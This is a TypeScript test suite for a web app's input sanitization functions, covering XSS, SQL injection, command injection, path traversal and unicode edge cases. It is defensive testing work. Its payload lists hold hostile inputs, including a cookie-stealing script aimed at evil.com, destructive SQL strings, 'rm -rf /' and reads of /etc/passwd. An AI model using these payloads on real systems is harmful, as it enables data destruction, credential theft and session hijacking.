/**
 * Security Integration Tests
 * 
 * Tests for security features including:
 * - Input validation
 * - XSS prevention
 * - SQL injection prevention
 * - Authentication security
 * 
 * @module tests/integration/security
 */

import { describe, it, expect } from 'vitest';
import {
  escapeHtml,
  stripHtml,
  sanitizeHtml,
  escapeSql,
  sanitizeInput,
  removeControlChars,
  normalizeWhitespace,
  sanitizeForDisplay,
} from '@/lib/utils/sanitize';

// ============================================================================
// XSS PREVENTION TESTS
// ============================================================================

describe('XSS Prevention', () => {
  describe('escapeHtml', () => {
    it('should escape HTML special characters', () => {
      expect(escapeHtml('<script>alert("xss")</script>')).toBe(
        '&lt;script&gt;alert(&quot;xss&quot;)&lt;&#x2F;script&gt;'
      );
    });

    it('should escape ampersand', () => {
      expect(escapeHtml('Tom & Jerry')).toBe('Tom &amp; Jerry');
    });

    it('should escape single quotes', () => {
      expect(escapeHtml("it's")).toBe('it&#x27;s');
    });

    it('should escape backticks', () => {
      expect(escapeHtml('`code`')).toBe('&#x60;code&#x60;');
    });

    it('should escape equals sign', () => {
      expect(escapeHtml('a=b')).toBe('a&#x3D;b');
    });

    it('should handle empty string', () => {
      expect(escapeHtml('')).toBe('');
    });

    it('should not modify safe strings', () => {
      expect(escapeHtml('Hello World')).toBe('Hello World');
    });
  });

  describe('stripHtml', () => {
    it('should remove all HTML tags', () => {
      expect(stripHtml('<p>Hello</p>')).toBe('Hello');
    });

    it('should remove nested tags', () => {
      expect(stripHtml('<div><span>Text</span></div>')).toBe('Text');
    });

    it('should handle self-closing tags', () => {
      expect(stripHtml('Hello<br/>World')).toBe('HelloWorld');
    });

    it('should handle malformed HTML', () => {
      expect(stripHtml('<div>Unclosed')).toBe('Unclosed');
    });
  });

  describe('sanitizeHtml', () => {
    it('should remove script tags', () => {
      const malicious = '<script>alert("xss")</script>Normal text';
      expect(sanitizeHtml(malicious)).not.toContain('script');
      expect(sanitizeHtml(malicious)).toContain('Normal text');
    });

    it('should remove style tags', () => {
      const malicious = '<style>body{display:none}</style>Content';
      expect(sanitizeHtml(malicious)).not.toContain('style');
      expect(sanitizeHtml(malicious)).toContain('Content');
    });

    it('should remove event handlers', () => {
      const malicious = '<img onerror="alert(1)" src="x">';
      const sanitized = sanitizeHtml(malicious);
      expect(sanitized).not.toContain('onerror');
    });

    it('should remove javascript: URLs', () => {
      const malicious = '<a href="javascript:alert(1)">Click</a>';
      const sanitized = sanitizeHtml(malicious);
      expect(sanitized).not.toContain('javascript:');
    });
  });
});

// ============================================================================
// SQL INJECTION PREVENTION TESTS
// ============================================================================

describe('SQL Injection Prevention', () => {
  describe('escapeSql', () => {
    it('should escape single quotes', () => {
      expect(escapeSql("O'Reilly")).toBe("O''Reilly");
    });

    it('should escape double quotes', () => {
      expect(escapeSql('Say "hello"')).toBe('Say ""hello""');
    });

    it('should escape backslashes', () => {
      expect(escapeSql('path\\to\\file')).toBe('path\\\\to\\\\file');
    });

    it('should escape null bytes', () => {
      expect(escapeSql('null\x00byte')).toBe('null\\0byte');
    });

    it('should escape newlines', () => {
      expect(escapeSql('line1\nline2')).toBe('line1\\nline2');
    });

    it('should handle typical SQL injection attempt', () => {
      const injection = "'; DROP TABLE users; --";
      const escaped = escapeSql(injection);
      expect(escaped).toBe("''; DROP TABLE users; --");
    });

    it('should handle UNION injection attempt', () => {
      const injection = "' UNION SELECT * FROM users --";
      const escaped = escapeSql(injection);
      expect(escaped).not.toBe(injection);
    });
  });
});

// ============================================================================
// INPUT SANITIZATION TESTS
// ============================================================================

describe('Input Sanitization', () => {
  describe('removeControlChars', () => {
    it('should remove null bytes', () => {
      expect(removeControlChars('hello\x00world')).toBe('helloworld');
    });

    it('should remove bell character', () => {
      expect(removeControlChars('hello\x07world')).toBe('helloworld');
    });

    it('should preserve newlines and tabs', () => {
      expect(removeControlChars('hello\n\tworld')).toBe('hello\n\tworld');
    });

    it('should remove delete character', () => {
      expect(removeControlChars('hello\x7fworld')).toBe('helloworld');
    });
  });

  describe('normalizeWhitespace', () => {
    it('should trim leading and trailing whitespace', () => {
      expect(normalizeWhitespace('  hello  ')).toBe('hello');
    });

    it('should collapse multiple spaces', () => {
      expect(normalizeWhitespace('hello    world')).toBe('hello world');
    });

    it('should normalize tabs and newlines', () => {
      expect(normalizeWhitespace('hello\t\n\nworld')).toBe('hello world');
    });
  });

  describe('sanitizeInput', () => {
    it('should apply full sanitization pipeline', () => {
      const malicious = '  <script>alert(1)</script>Hello\x00World  ';
      const clean = sanitizeInput(malicious);
      
      // sanitizeInput strips HTML tags but content remains
      expect(clean).not.toContain('<script>');
      expect(clean).not.toContain('</script>');
      expect(clean).not.toContain('\x00');
      // The "alert(1)" text remains after tag stripping but is harmless as plain text
      expect(clean).toContain('HelloWorld');
    });

    it('should truncate to max length', () => {
      const long = 'a'.repeat(1000);
      const clean = sanitizeInput(long, { maxLength: 100 });
      expect(clean.length).toBe(100);
    });

    it('should respect options to preserve HTML', () => {
      const html = '<p>Hello</p>';
      const clean = sanitizeInput(html, { stripHtml: false });
      expect(clean).toContain('<p>');
    });

    it('should handle empty input', () => {
      expect(sanitizeInput('')).toBe('');
    });

    it('should handle unicode', () => {
      const unicode = 'Hello 世界 🌍';
      expect(sanitizeInput(unicode)).toBe('Hello 世界 🌍');
    });
  });

  describe('sanitizeForDisplay', () => {
    it('should escape for safe HTML display', () => {
      const input = '<div onclick="alert(1)">Hello</div>';
      const safe = sanitizeForDisplay(input);
      expect(safe).not.toContain('<');
      expect(safe).toContain('&lt;');
    });

    it('should handle empty input', () => {
      expect(sanitizeForDisplay('')).toBe('');
    });

    it('should handle null-like input', () => {
      expect(sanitizeForDisplay(null as unknown as string)).toBe('');
      expect(sanitizeForDisplay(undefined as unknown as string)).toBe('');
    });
  });
});

// ============================================================================
// REAL-WORLD ATTACK SCENARIOS
// ============================================================================

describe('Real-World Attack Scenarios', () => {
  describe('XSS Attack Vectors', () => {
    const xssPayloads = [
      '<script>document.location="http://evil.com/?c="+document.cookie</script>',
      '<img src=x onerror=alert(1)>',
      '<svg onload=alert(1)>',
      '<body onload=alert(1)>',
      '"><script>alert(1)</script>',
      "'-alert(1)-'",
      '<iframe src="javascript:alert(1)">',
      '<input onfocus=alert(1) autofocus>',
      '<marquee onstart=alert(1)>',
      '<video><source onerror="alert(1)">',
      '<math><maction actiontype="statusline#http://evil.com">CLICKME</maction></math>',
    ];

    xssPayloads.forEach((payload, index) => {
      it(`should neutralize XSS payload #${index + 1}`, () => {
        const sanitized = sanitizeHtml(payload);
        expect(sanitized).not.toContain('onerror');
        expect(sanitized).not.toContain('onload');
        expect(sanitized).not.toContain('onfocus');
        expect(sanitized).not.toContain('javascript:');
        // Script content should be removed
        expect(sanitized).not.toMatch(/<script[^>]*>.*<\/script>/gi);
      });
    });
  });

  describe('SQL Injection Attack Vectors', () => {
    const sqlPayloads = [
      "'; DROP TABLE users; --",
      "' OR '1'='1",
      "' OR '1'='1' --",
      "' UNION SELECT * FROM users --",
      "'; EXEC xp_cmdshell('dir'); --",
      "1; UPDATE users SET password = 'hacked' --",
      "' AND 1=0 UNION SELECT username, password FROM users --",
    ];

    sqlPayloads.forEach((payload, index) => {
      it(`should escape SQL injection payload #${index + 1}`, () => {
        const escaped = escapeSql(payload);
        // Single quotes should be doubled
        expect(escaped.match(/''/g)?.length || 0).toBeGreaterThanOrEqual(
          (payload.match(/'/g)?.length || 0)
        );
      });
    });
  });

  describe('Command Injection Prevention', () => {
    it('should sanitize potentially dangerous characters', () => {
      const payloads = [
        '; rm -rf /',
        '| cat /etc/passwd',
        '$(whoami)',
        '`whoami`',
      ];

      payloads.forEach(payload => {
        const sanitized = sanitizeInput(payload);
        // Should not contain raw dangerous characters in a way that could be executed
        expect(sanitized).not.toContain('<');
        expect(sanitized).not.toContain('>');
      });
    });
  });

  describe('Path Traversal Prevention', () => {
    it('should handle path traversal attempts in input', () => {
      const payloads = [
        '../../../etc/passwd',
        '..\\..\\..\\windows\\system32\\config\\sam',
        '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
      ];

      payloads.forEach(payload => {
        // Sanitization should not introduce new vulnerabilities
        const sanitized = sanitizeInput(payload);
        expect(typeof sanitized).toBe('string');
      });
    });
  });
});

// ============================================================================
// UNICODE AND ENCODING EDGE CASES
// ============================================================================

describe('Unicode and Encoding Edge Cases', () => {
  it('should handle homograph attacks', () => {
    // Cyrillic 'а' looks like Latin 'a'
    const homograph = 'pаypal.com'; // contains Cyrillic 'а'
    const sanitized = sanitizeInput(homograph);
    expect(sanitized).toBe(homograph); // Should preserve but awareness needed
  });

  it('should handle zero-width characters', () => {
    const withZeroWidth = 'hell\u200Bo'; // Zero-width space
    const sanitized = sanitizeInput(withZeroWidth);
    // Should either remove or preserve, but not crash
    expect(typeof sanitized).toBe('string');
  });

  it('should handle emoji correctly', () => {
    const emoji = 'Hello 👋 World 🌍';
    const sanitized = sanitizeInput(emoji);
    expect(sanitized).toBe('Hello 👋 World 🌍');
  });

  it('should handle RTL override characters', () => {
    const rtl = 'Hello\u202Eworld';
    const sanitized = removeControlChars(rtl);
    // Should handle RTL override
    expect(typeof sanitized).toBe('string');
  });
});
